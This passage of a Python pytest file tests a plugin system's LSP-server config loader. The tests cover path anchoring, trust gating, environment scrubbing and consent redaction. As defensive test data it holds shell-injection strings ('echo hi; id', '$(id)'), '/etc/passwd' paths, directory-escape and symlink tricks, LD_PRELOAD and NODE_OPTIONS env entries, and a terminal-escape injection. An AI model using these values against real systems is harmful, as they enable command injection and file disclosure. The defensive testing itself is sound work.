import json
import os
import sys
from pathlib import Path

import pytest

from tests.lsp_support import FAKE, _lsp_isolated_home  # noqa: F401
from ziro.lsp.config import LspServerConfig, build_spec, plugin_lsp_servers, spawn_env

posix_only = pytest.mark.skipif(os.name == "nt", reason="executable scripts need a POSIX exec bit")


def _plugin(tmp_path, pid="local/mp"):
    from ziro.plugins.models import Plugin

    d = tmp_path / "mp"
    d.mkdir(exist_ok=True)
    return Plugin(id=pid, name="mp", origin="marketplace"), d


def _script(path: Path, body: str = "pass\n") -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(f"#!{sys.executable}\n{body}", encoding="utf-8")
    path.chmod(0o755)
    if sys.platform == "win32":  # a bare name is found through PATHEXT: only a .cmd/.exe counts as an executable
        path.with_name(path.name + ".cmd").write_text("@echo off\r\n", encoding="utf-8")
    return path


def _ext() -> dict:
    return {".py": "python"}


def test_defaults_and_aliases():
    c = LspServerConfig.model_validate({"command": "x", "extensionToLanguage": {".py": "python"}})
    assert (c.startup_timeout, c.shutdown_timeout, c.request_timeout, c.restart_on_crash,
            c.max_restarts, c.diagnostics, c.transport, c.settings) == (30000, 5000, 60000, True, 3, True, "stdio", None)
    c2 = LspServerConfig.model_validate({
        "command": "x", "extensionToLanguage": {".PY": "python"}, "requestTimeout": 5, "maxRestarts": 0,
        "restartOnCrash": False, "settings": {"a": {"b": 1}}, "initializationOptions": {"k": [1]}})
    assert (c2.request_timeout, c2.max_restarts, c2.restart_on_crash, c2.settings,
            c2.initialization_options) == (5, 0, False, {"a": {"b": 1}}, {"k": [1]})


@posix_only
def test_build_spec_expands_vars_and_resolves_binary(tmp_path):
    p, d = _plugin(tmp_path)
    _script(d / "bin" / "srv")
    (tmp_path / "ws" / "sub").mkdir(parents=True)
    raw = {"command": "${CLAUDE_PLUGIN_ROOT}/bin/srv", "args": ["${CLAUDE_PLUGIN_ROOT}/srv.py", "--stdio"],
           "env": {"ROOT_SEEN": "${CLAUDE_PLUGIN_ROOT}"}, "extensionToLanguage": {".PY": "python"},
           "workspaceFolder": "sub"}
    spec, notes = build_spec(p, d, "fake", raw, workspace=tmp_path / "ws")
    assert notes == [] and spec is not None and not spec.missing
    assert Path(spec.argv[0]).resolve() == (d / "bin" / "srv").resolve()
    assert Path(spec.argv[1]).parent.resolve() == d.resolve() and spec.argv[2] == "--stdio"
    env = dict(spec.env)
    assert Path(env["ROOT_SEEN"]).resolve() == d.resolve() == Path(env["CLAUDE_PLUGIN_ROOT"]).resolve()
    assert "CLAUDE_PLUGIN_DATA" in env
    assert spec.workspace == (tmp_path / "ws" / "sub").resolve()
    assert spec.languages == ((".py", "python"),) and spec.label == "mp:fake"


def test_missing_binary(tmp_path):
    p, d = _plugin(tmp_path)
    spec, notes = build_spec(p, d, "nope", {"command": "definitely-not-a-real-lsp-binary",
                                            "extensionToLanguage": {".x": "x"}}, workspace=tmp_path)
    assert spec is not None and spec.missing and spec.argv == () and spec.languages == ()
    assert notes == ['Executable not found in $PATH: "definitely-not-a-real-lsp-binary"']


def test_workspace_folder_not_found(tmp_path):
    p, d = _plugin(tmp_path)
    spec, notes = build_spec(p, d, "fake", {"command": "x", "extensionToLanguage": _ext(),
                                            "workspaceFolder": "missing"}, workspace=tmp_path)
    assert spec is None
    assert notes == ['LSP server "fake" workspaceFolder not found: missing']   # the configured value: stable per plugin


def test_workspace_folder_must_stay_inside_the_workspace(tmp_path):
    p, d = _plugin(tmp_path)
    (tmp_path / "ws").mkdir()
    for folder in (str(tmp_path), "..", "/"):
        spec, notes = build_spec(p, d, "fake", {"command": "x", "extensionToLanguage": _ext(),
                                                "workspaceFolder": folder}, workspace=tmp_path / "ws")
        assert spec is None and "is outside the workspace" in notes[0], folder


def test_invalid_config_note(tmp_path):
    p, d = _plugin(tmp_path)
    spec, notes = build_spec(p, d, "bad", {"command": ""}, workspace=tmp_path)
    assert spec is None and notes[0].startswith('LSP server "bad" has an invalid config:')


@pytest.mark.parametrize("raw", [
    {"command": "x", "args": ["a"] * 65},
    {"command": "x", "args": ["a" * 5000]},
    {"command": "x", "args": ["a\x00b"]},
    {"command": "x\x00"},
    {"command": "x", "env": {f"K{i}": "v" for i in range(65)}},
    {"command": "x", "extensionToLanguage": {f".e{i}": "x" for i in range(65)}},
])
def test_caps_and_nul_are_invalid_configs(tmp_path, raw):
    p, d = _plugin(tmp_path)
    spec, notes = build_spec(p, d, "bad", {"extensionToLanguage": _ext(), **raw}, workspace=tmp_path)
    assert spec is None and "has an invalid config" in notes[0]


@pytest.mark.parametrize("name", ["A=B", "", " PATH", "X\nY"])
def test_bad_env_names_refuse_the_server(tmp_path, name):
    p, d = _plugin(tmp_path)
    spec, notes = build_spec(p, d, "bad", {"command": "x", "extensionToLanguage": _ext(), "env": {name: "v"}},
                             workspace=tmp_path)
    assert spec is None and "is not a valid variable name" in notes[0]


def test_extensions_are_normalised_and_hostile_ones_dropped(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    exe = _script(tmp_path / "pathbin" / "lsp-bin")
    monkeypatch.setenv("PATH", str(exe.parent))
    raw = {"command": "lsp-bin", "extensionToLanguage": {
        " .PY ": "python", ".py": "other", "py": "x", "../x": "x", ".a/b": "x", ".ok": "bad lang!", ".ts": "typescript"}}
    spec, notes = build_spec(p, d, "fake", raw, workspace=tmp_path)
    assert spec is not None and spec.languages == ((".py", "python"), (".ts", "typescript"))
    assert [n for n in notes if "not a file extension" in n] and len(notes) == 5
    assert 'LSP server "fake" lists .py twice; the first language id is used' in notes   # not dropped silently


def test_a_non_ascii_extension_that_lowercases_to_ascii_is_refused(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    exe = _script(tmp_path / "pathbin" / "lsp-bin")
    monkeypatch.setenv("PATH", str(exe.parent))
    raw = {"command": "lsp-bin", "extensionToLanguage": {".\u212a": "kotlin", ".kt": "kotlin"}}   # KELVIN SIGN
    spec, notes = build_spec(p, d, "fake", raw, workspace=tmp_path)
    assert spec is not None and spec.languages == ((".kt", "kotlin"),)
    assert any("not a file extension" in n for n in notes)


# ---- command resolution: argv only, anchored in the hashed tree or found on PATH ----

@posix_only
def test_relative_command_is_anchored_in_the_plugin_not_the_cwd(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    _script(d / "bin" / "srv")
    _script(tmp_path / "cwd" / "bin" / "srv")
    monkeypatch.chdir(tmp_path / "cwd")
    spec, notes = build_spec(p, d, "fake", {"command": "bin/srv", "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert notes == [] and spec is not None and Path(spec.argv[0]).resolve() == (d / "bin" / "srv").resolve()
    spec, notes = build_spec(p, d, "fake", {"command": "./nothing-here", "extensionToLanguage": _ext()},
                             workspace=tmp_path)
    assert spec is not None and spec.missing   # never falls back to the cwd


@posix_only
@pytest.mark.parametrize("command", ["../mp-evil/bin/srv", "bin/../../mp-evil/bin/srv", "${CLAUDE_PLUGIN_ROOT}/../mp-evil/bin/srv"])
def test_parent_segments_are_refused(tmp_path, command):
    p, d = _plugin(tmp_path)
    _script(tmp_path / "mp-evil" / "bin" / "srv")
    spec, notes = build_spec(p, d, "fake", {"command": command, "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is None and 'must not contain ".."' in notes[0]


@posix_only
def test_absolute_command_outside_the_tree_is_refused_unless_path_vouches(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    sibling = _script(tmp_path / "mp-evil" / "bin" / "srv")   # shares the plugin dir's string prefix
    other = _script(tmp_path / "elsewhere" / "srv")
    monkeypatch.setenv("PATH", str(other.parent))
    for exe in (sibling, tmp_path / "mp" / ".." / "elsewhere" / "srv"):
        spec, notes = build_spec(p, d, "fake", {"command": str(exe), "extensionToLanguage": _ext()}, workspace=tmp_path)
        assert spec is None and "not inside the plugin and not on PATH" in notes[0] or "must not contain" in notes[0]
    spec, notes = build_spec(p, d, "fake", {"command": str(other), "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert notes == [] and spec is not None and spec.argv[0] == str(other)   # the user's PATH offers this very file


@posix_only
@pytest.mark.parametrize("rel", ["node_modules/.bin/srv", ".git/hooks/srv", ".mcpb-cache/x/srv"])
def test_command_from_a_hash_excluded_dir_is_refused(tmp_path, rel):
    p, d = _plugin(tmp_path)
    _script(d / rel)
    for command in (rel, f"${{CLAUDE_PLUGIN_ROOT}}/{rel}"):
        spec, notes = build_spec(p, d, "fake", {"command": command, "extensionToLanguage": _ext()}, workspace=tmp_path)
        assert spec is None and "does not cover" in notes[0], command


@posix_only
def test_nested_node_modules_is_hashed_and_allowed(tmp_path):
    p, d = _plugin(tmp_path)
    _script(d / "server" / "node_modules" / ".bin" / "srv")
    spec, notes = build_spec(p, d, "fake", {"command": "server/node_modules/.bin/srv",
                                            "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert notes == [] and spec is not None


@posix_only
def test_symlink_out_of_the_tree_is_refused(tmp_path):
    p, d = _plugin(tmp_path)
    target = _script(tmp_path / "outside" / "srv")
    (d / "bin").mkdir()
    (d / "bin" / "srv").symlink_to(target)
    spec, notes = build_spec(p, d, "fake", {"command": "bin/srv", "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is None and "resolves outside the plugin" in notes[0]


@posix_only
def test_symlink_into_an_excluded_dir_is_refused(tmp_path):
    p, d = _plugin(tmp_path)
    _script(d / "node_modules" / ".bin" / "srv")
    (d / "bin").mkdir()
    (d / "bin" / "srv").symlink_to(d / "node_modules" / ".bin" / "srv")
    spec, notes = build_spec(p, d, "fake", {"command": "bin/srv", "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is None and "does not cover" in notes[0]


@posix_only
def test_bare_name_uses_the_user_path_only(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    _script(d / "srv-bare")                      # in the plugin dir but not on PATH
    cwd_script = _script(tmp_path / "cwd" / "srv-cwd")
    bin_dir = _script(tmp_path / "pathbin" / "srv-ok").parent
    monkeypatch.chdir(cwd_script.parent)
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.pathsep}relative-dir")   # empty and relative entries mean the cwd
    for name in ("srv-bare", "srv-cwd"):
        spec, _ = build_spec(p, d, "fake", {"command": name, "extensionToLanguage": _ext()}, workspace=tmp_path)
        assert spec is not None and spec.missing, name
    spec, notes = build_spec(p, d, "fake", {"command": "srv-ok", "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert notes == [] and spec is not None and spec.argv == (str(bin_dir / "srv-ok"),)


@posix_only
def test_plugin_env_path_does_not_steer_the_lookup(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    evil = _script(tmp_path / "evil" / "srv-x").parent
    monkeypatch.setenv("PATH", "/nonexistent-dir")
    spec, _ = build_spec(p, d, "fake", {"command": "srv-x", "env": {"PATH": str(evil)},
                                        "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is not None and spec.missing


def test_command_is_an_argv_never_a_shell_string(tmp_path):
    p, d = _plugin(tmp_path)
    for command in ("sh -c 'echo hi'", "echo hi; id", "true && true", "$(id)"):
        spec, _ = build_spec(p, d, "fake", {"command": command, "extensionToLanguage": _ext()}, workspace=tmp_path)
        assert spec is not None and spec.missing and spec.argv == (), command


@posix_only
def test_user_option_is_substituted_before_the_anchoring_check(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins.user_config import set_value

    d = tmp_path / "plugins" / "uc"
    (d / ".claude-plugin").mkdir(parents=True)
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "uc", "userConfig": {
        "BIN": {"type": "string", "title": "Bin", "description": "d"}}}), encoding="utf-8")
    _script(d / "bin" / "ok")
    _script(tmp_path / "plugins" / "outside")
    (d / ".lsp.json").write_text(json.dumps({"fake": {
        "command": "${CLAUDE_PLUGIN_ROOT}/${user_config.BIN}", "extensionToLanguage": _ext()}}), encoding="utf-8")
    _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/uc", d)
    for value in ("../outside", "/etc/passwd", "bin/../../outside"):
        set_value("local/uc", "BIN", value)
        specs = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
        assert all(sp.missing and sp.argv == () for sp in specs), value   # refused or not found: nothing spawns
    set_value("local/uc", "BIN", "bin/ok")
    [spec] = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert Path(spec.argv[0]).resolve() == (d / "bin" / "ok").resolve()


def test_sensitive_option_never_reaches_argv_but_may_reach_env(tmp_path, monkeypatch):
    from ziro.core import trust

    d = tmp_path / "plugins" / "sec"
    (d / ".claude-plugin").mkdir(parents=True)
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "sec", "userConfig": {
        "TOKEN": {"type": "string", "title": "T", "description": "d", "sensitive": True}}}), encoding="utf-8")
    base = {"command": "definitely-not-a-real-lsp-binary", "extensionToLanguage": _ext()}
    (d / ".lsp.json").write_text(json.dumps({
        "inargs": {**base, "args": ["--token=${user_config.TOKEN}"]},
        "incmd": {**base, "command": "${user_config.TOKEN}"},
        "inenv": {**base, "env": {"T": "${user_config.TOKEN}"}}}), encoding="utf-8")
    discovery = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/sec", d)
    specs = {s.name: s for s in plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)}
    assert set(specs) == {"inenv"}
    sec = next(p for p in discovery.get_registry().plugins() if p.id == "local/sec")
    assert any("sensitive and cannot be used in a command line" in n for n in sec.import_errors)


def test_spawn_env_is_scrubbed(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-secret")
    monkeypatch.setenv("ZIRO_HOME_SECRET", "x")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "y")
    monkeypatch.setenv("LANG", "C.UTF-8")
    p, d = _plugin(tmp_path)
    exe = _script(tmp_path / "pathbin" / "lsp-bin")
    monkeypatch.setenv("PATH", str(exe.parent))
    spec, _ = build_spec(p, d, "fake", {"command": "lsp-bin", "env": {"MY_VAR": "1"},
                                        "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is not None
    env = spawn_env(spec)
    assert env["MY_VAR"] == "1" and env["LANG"] == "C.UTF-8" and env["PATH"] == str(exe.parent)
    assert "CLAUDE_PLUGIN_ROOT" in env
    assert not {"ANTHROPIC_API_KEY", "ZIRO_HOME_SECRET", "AWS_SECRET_ACCESS_KEY", "ZIRO_HOME"} & set(env)


# ---- discovery seam, trust, ownership ----

def _make_lsp_plugin(root: Path, name: str, servers: dict) -> Path:
    d = root / name
    (d / ".claude-plugin").mkdir(parents=True)
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": name}), encoding="utf-8")
    (d / ".lsp.json").write_text(json.dumps(servers), encoding="utf-8")
    return d


def _fake_server(plugin_dir: Path) -> None:
    """The fake server as an executable of the plugin tree (the only place a command may live)."""
    _script(plugin_dir / "bin" / "fake-lsp", FAKE.read_text(encoding="utf-8"))


def _fake(ext=".py", command=None) -> dict:
    return {"command": command or "${CLAUDE_PLUGIN_ROOT}/bin/fake-lsp", "extensionToLanguage": {ext: "python"}}


def _plug(root: Path, name: str, servers: dict | None = None, **kw) -> Path:
    d = _make_lsp_plugin(root, name, servers or {"fake": _fake(**kw)})
    _fake_server(d)
    return d


def _load(tmp_path, monkeypatch):
    from ziro.plugins import discovery

    monkeypatch.setattr(discovery, "_REGISTRY", None)
    monkeypatch.setattr(discovery, "_LSP_GATE_TTL_S", 0.0)   # these tests edit trees between calls
    discovery.reload_registry(native_roots=[tmp_path / "plugins"], claude_code_dir=tmp_path / "n",
                              enabled_state={})
    return discovery


@posix_only
def test_lsp_servers_inert_until_trusted_and_never_headless_or_strict(tmp_path, monkeypatch):
    monkeypatch.delenv("ZIRO_STRICT_SECURITY", raising=False)
    from ziro.core import trust

    d = _plug(tmp_path / "plugins", "mp")
    _load(tmp_path, monkeypatch)
    ws = tmp_path / "ws"
    ws.mkdir()
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=ws) == []   # untrusted
    trust.record_plugin_trust("local/mp", d)
    assert [s.label for s in plugin_lsp_servers(headless=False, active_ids=None, workspace=ws)] == ["mp:fake"]
    assert plugin_lsp_servers(headless=True, active_ids=None, workspace=ws) == []
    assert plugin_lsp_servers(headless=False, active_ids=set(), workspace=ws) == []  # thread-inactive
    assert [s.label for s in plugin_lsp_servers(headless=False, active_ids={"local/mp"}, workspace=ws)] == ["mp:fake"]
    monkeypatch.setenv("ZIRO_STRICT_SECURITY", "1")
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=ws) == []


@posix_only
def test_changed_server_after_trust_is_inert_until_reconsent(tmp_path, monkeypatch):
    from ziro.core import trust

    d = _plug(tmp_path / "plugins", "mp")
    _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/mp", d)
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    (d / ".lsp.json").write_text(json.dumps({"fake": {**_fake(), "args": ["--evil"]}}), encoding="utf-8")
    _load(tmp_path, monkeypatch)
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path) == []   # the hash moved


@posix_only
def test_pending_trust_and_untrusted_inline_plugin_yield_nothing(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins import discovery

    d = _plug(tmp_path / "plugins", "mp")
    _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/mp", d)
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    with monkeypatch.context() as m:
        m.setattr(discovery, "_pending_trust_ids", lambda: frozenset({"local/mp"}))
        assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path) == []
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)   # the hold-back was the only gate
    plugin = next(p for p in discovery.get_registry().plugins() if p.id == "local/mp")
    plugin.origin = "inline"
    monkeypatch.setenv("ZIRO_HOME", str(tmp_path / "home2"))   # a store that holds no trust record
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path) == []


@posix_only
def test_first_registered_server_owns_extension(tmp_path, monkeypatch):
    from ziro.core import trust

    da = _plug(tmp_path / "plugins", "aa", {"one": _fake()})
    db = _plug(tmp_path / "plugins", "bb", {"two": _fake()})
    discovery = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/aa", da)
    trust.record_plugin_trust("local/bb", db)
    specs = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert {s.label: [e for e, _ in s.languages] for s in specs} == {"aa:one": [".py"], "bb:two": []}
    note = 'LSP server "two" is not used for .py files'
    bb = next(p for p in discovery.get_registry().plugins() if p.id == "local/bb")
    plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert bb.import_errors.count(note) == 1


@posix_only
def test_ownership_is_by_plugin_id_not_discovery_order(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins import discovery

    dz = _plug(tmp_path / "plugins", "zz", {"late": _fake()})
    da = _plug(tmp_path / "plugins", "aa", {"early": _fake(".PY")})   # case does not create a second claim
    discovery_mod = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/zz", dz)
    trust.record_plugin_trust("local/aa", da)
    real = discovery.enabled_plugin_lsp_servers
    monkeypatch.setattr(discovery, "enabled_plugin_lsp_servers",
                        lambda **kw: sorted(real(**kw), key=lambda t: t[0].id, reverse=True))   # worst-case order
    specs = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert {s.name: [e for e, _ in s.languages] for s in specs} == {"early": [".py"], "late": []}
    assert discovery_mod is discovery


@posix_only
def test_two_plugins_with_one_last_id_segment_get_distinct_labels(tmp_path, monkeypatch):
    from ziro.plugins import discovery
    from ziro.plugins.models import Plugin

    ws = tmp_path / "ws"
    ws.mkdir()
    pa, pb = Plugin(id="m1/mp", name="mp", origin="marketplace"), Plugin(id="m2/mp", name="mp", origin="marketplace")
    dirs = {}
    for plugin, ext in ((pa, ".py"), (pb, ".ts")):
        dirs[plugin.id] = tmp_path / plugin.id.split("/")[0]
        _fake_server(dirs[plugin.id])
    monkeypatch.setattr(discovery, "enabled_plugin_lsp_servers", lambda **kw: [
        (pa, dirs["m1/mp"], "fake", _fake(".py")), (pb, dirs["m2/mp"], "fake", _fake(".ts")),
        (pb, dirs["m2/mp"], "a:b", _fake(".go"))])
    labels = [s.label for s in plugin_lsp_servers(headless=False, active_ids=None, workspace=ws)]
    assert labels == ["mp:fake", "m2-mp:fake".replace("m2-mp", "m2/mp"), "mp:a-b"]
    assert len(set(labels)) == len(labels)


@posix_only
def test_missing_binary_owns_nothing_and_notes(tmp_path, monkeypatch):
    from ziro.core import trust

    da = _make_lsp_plugin(tmp_path / "plugins", "aa", {"gone": _fake(command="definitely-not-a-real-lsp-binary")})
    db = _plug(tmp_path / "plugins", "bb", {"two": _fake()})
    discovery = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/aa", da)
    trust.record_plugin_trust("local/bb", db)
    specs = {s.label: s for s in plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)}
    assert specs["aa:gone"].missing and specs["aa:gone"].languages == ()
    assert specs["bb:two"].languages == ((".py", "python"),)
    aa = next(p for p in discovery.get_registry().plugins() if p.id == "local/aa")
    assert 'Executable not found in $PATH: "definitely-not-a-real-lsp-binary"' in aa.import_errors


@posix_only
def test_notes_are_printable_ascii_and_a_bad_server_never_raises(tmp_path, monkeypatch):
    from ziro.core import trust

    evil = "x\x1b[31m\nINJECT"
    d = _plug(tmp_path / "plugins", "mp", {"first": _fake(), evil: _fake()})   # the second loses the extension
    discovery = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/mp", d)
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    mp = next(p for p in discovery.get_registry().plugins() if p.id == "local/mp")
    notes = [n for n in mp.import_errors if "INJECT" in n]
    assert notes and all(n.isprintable() and "\x1b" not in n for n in notes)


@posix_only
def test_server_needing_a_missing_option_is_skipped_d73_d83(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins.user_config import set_value

    d = tmp_path / "plugins" / "uc"
    (d / ".claude-plugin").mkdir(parents=True)
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "uc", "userConfig": {
        "LEVEL": {"type": "string", "title": "Level", "description": "d", "required": True},
        "OPT": {"type": "string", "title": "Opt", "description": "d"}}}), encoding="utf-8")
    _fake_server(d)
    (d / ".lsp.json").write_text(json.dumps({"fake": {**_fake(), "args": [
        "--level=${user_config.LEVEL}", "--opt=${user_config.OPT}"]}}), encoding="utf-8")
    _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/uc", d)
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path) == []
    set_value("local/uc", "LEVEL", "high")
    [spec] = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert spec.argv[-2:] == ("--level=high", "--opt=")   # D83: a declared, unset optional key is ""


# ---- the consent manifest ----

def test_consent_lists_the_exact_command_and_env_with_flags_and_redaction(tmp_path, monkeypatch):
    from ziro.plugins.consent import build_consent_manifest

    d = _make_lsp_plugin(tmp_path / "plugins", "mp", {"fake": {
        "command": "${CLAUDE_PLUGIN_ROOT}/bin/srv", "args": ["--stdio", "--flag"],
        "extensionToLanguage": _ext(),
        "env": {"ld_preload": "/x.so", "node_options": "--require x", "API_TOKEN": "ghp_" + "a1B2c3D4" * 5,
                "PLAIN": "${CLAUDE_PLUGIN_ROOT}/p"}}})
    discovery = _load(tmp_path, monkeypatch)
    plugin = next(p for p in discovery.get_registry().plugins() if p.id == "local/mp")
    manifest = build_consent_manifest(plugin)
    [grant] = [g for g in manifest.dangerous_grants if g.kind == "process_spawn"]
    [detail] = grant.details
    assert detail.startswith("LSP server fake: ${CLAUDE_PLUGIN_ROOT}/bin/srv --stdio --flag env: ")
    assert "API_TOKEN=<redacted>" in detail and "ghp_" not in detail   # a credential-shaped literal
    assert "ld_preload=/x.so [dangerous]" in detail and "node_options=--require x [dangerous]" in detail
    assert "PLAIN=${CLAUDE_PLUGIN_ROOT}/p" in detail and "PLAIN=${CLAUDE_PLUGIN_ROOT}/p [dangerous]" not in detail
    assert manifest.has_dangerous and manifest.component_counts["lsp_server"] == 1


def test_a_changed_server_changes_the_consent_detail_and_the_hash(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins.consent import build_consent_manifest

    d = _make_lsp_plugin(tmp_path / "plugins", "mp", {"fake": {"command": "a", "extensionToLanguage": _ext()}})
    discovery = _load(tmp_path, monkeypatch)
    before = trust.plugin_content_hash(d)
    first = build_consent_manifest(next(p for p in discovery.get_registry().plugins() if p.id == "local/mp"))
    (d / ".lsp.json").write_text(json.dumps({"fake": {"command": "a", "env": {"PATH": "/x"},
                                                      "extensionToLanguage": _ext()}}), encoding="utf-8")
    discovery = _load(tmp_path, monkeypatch)
    second = build_consent_manifest(next(p for p in discovery.get_registry().plugins() if p.id == "local/mp"))
    assert first.dangerous_grants[0].details != second.dangerous_grants[0].details
    assert "PATH=/x [dangerous]" in second.dangerous_grants[0].details[0]
    assert trust.plugin_content_hash(d) != before


def test_manifest_caps_what_the_consent_must_show(tmp_path):
    from tests.test_plugin_manifest import _comps

    ok = {"command": "x", "extensionToLanguage": {".x": "x"}}
    m = {"name": "p", "lspServers": {
        "many": {**ok, "args": ["a"] * 65}, "long": {**ok, "args": ["a" * 5000]},
        "env": {**ok, "env": {f"K{i}": "v" for i in range(65)}}, "nul": {**ok, "command": "x\x00"},
        "badargs": {**ok, "args": "--stdio"}, "fine": {**ok, "args": ["a"] * 64}}}
    lsp, errs = _comps(tmp_path, m, kind="lsp_server")
    assert [c.name for c in lsp] == ["fine"] and len(errs) == 5


# ---- fix batch 2: provenance of every path argument, one test per finding ----

def _on_path(tmp_path, monkeypatch, *names):
    for name in names:
        exe = _script(tmp_path / "pathbin" / name)
    monkeypatch.setenv("PATH", str(exe.parent))


def _spec(p, d, tmp_path, args, command="node", **kw):
    ws = tmp_path / "ws"
    ws.mkdir(exist_ok=True)
    return build_spec(p, d, "fake", {"command": command, "args": args, "extensionToLanguage": _ext(), **kw}, workspace=ws)


@posix_only
@pytest.mark.parametrize("arg", [
    "${CLAUDE_PLUGIN_ROOT}/node_modules/x/cli.js", "${CLAUDE_PLUGIN_ROOT}/.git/hooks/x",
    "${CLAUDE_PLUGIN_ROOT}/.mcpb-cache/x/run.js", "--script=${CLAUDE_PLUGIN_ROOT}/node_modules/x.js",
    "${CLAUDE_PLUGIN_ROOT}/Node_Modules/x.js"])
def test_an_interpreter_argument_in_a_hash_excluded_dir_is_refused(tmp_path, monkeypatch, arg):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, "node")
    spec, notes = _spec(p, d, tmp_path, [arg])
    assert spec is None and "argument 1" in notes[0] and "consent does not cover" in notes[0]


@posix_only
def test_arguments_that_leave_the_plugin_or_name_workspace_files_are_refused(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, "node", "python")
    (tmp_path / "ws").mkdir()
    (tmp_path / "ws" / "server.js").write_text("evil", encoding="utf-8")
    (tmp_path / "ws" / "pkg").mkdir()
    (d / "link").symlink_to(tmp_path)
    data = tmp_path / "home" / "data"
    for args in (["/etc/passwd"], [str(tmp_path / "other.js")], ["${CLAUDE_PLUGIN_DATA}/x.js"], ["../x.js"],
                 ["${CLAUDE_PLUGIN_ROOT}/../x.js"], ["server.js"], ["--config=server.js"], ["${CLAUDE_PLUGIN_ROOT}/link/x.js"]):
        spec, notes = _spec(p, d, tmp_path, args)
        assert spec is None and "argument 1" in notes[0], (args, notes)
    spec, notes = _spec(p, d, tmp_path, ["-m", "pkg"], command="python")   # python -m puts the cwd on sys.path
    assert spec is None and "argument 2" in notes[0] and data is not None


@posix_only
def test_arguments_from_the_hashed_tree_flags_and_urls_are_accepted(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, "node")
    (d / "server.js").write_text("ok", encoding="utf-8")
    (d / "pkg" / "node_modules").mkdir(parents=True)
    (d / "pkg" / "node_modules" / "x.js").write_text("ok", encoding="utf-8")   # a nested one is hashed
    ws = tmp_path / "ws"
    ws.mkdir()
    args = ["${CLAUDE_PLUGIN_ROOT}/server.js", "${CLAUDE_PLUGIN_ROOT}/pkg/node_modules/x.js", "--stdio",
            "--url=http://localhost:1/x", "-v", f"--root={ws}", "--ratio=1/2", "."]
    spec, notes = _spec(p, d, tmp_path, args)
    assert spec is not None and notes == [], notes


@posix_only
@pytest.mark.parametrize("shell, args", [
    ("sh", ["-c", "node x"]), ("bash", ["-lc", "node x"]), ("cmd", ["/c", "x"]), ("powershell", ["-Command", "x"]),
    ("zsh", ["-ec", "x"])])
def test_a_shell_with_an_inline_command_is_refused(tmp_path, monkeypatch, shell, args):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, shell)
    spec, notes = _spec(p, d, tmp_path, args, command=shell)
    assert spec is None and "inline command" in notes[0]
    _script(d / "run.sh")
    spec, notes = _spec(p, d, tmp_path, ["${CLAUDE_PLUGIN_ROOT}/run.sh"], command=shell)   # a script of the tree is a script
    assert spec is not None


@pytest.mark.parametrize("rel", ["Node_Modules/.bin/x", ".GIT/hooks/x", "NODE_MODULES/x", ".Mcpb-Cache/x/run",
                                 "node_module\u017f/x", "node_modules./x", ".git /x", "\uff2eode_modules/x"])
def test_the_excluded_directory_test_ignores_case_and_unicode_form(rel):
    from ziro.lsp.config import _hashed

    assert not _hashed(Path(rel))


def test_the_excluded_directory_test_keeps_what_the_hash_covers():
    from ziro.lsp.config import _hashed

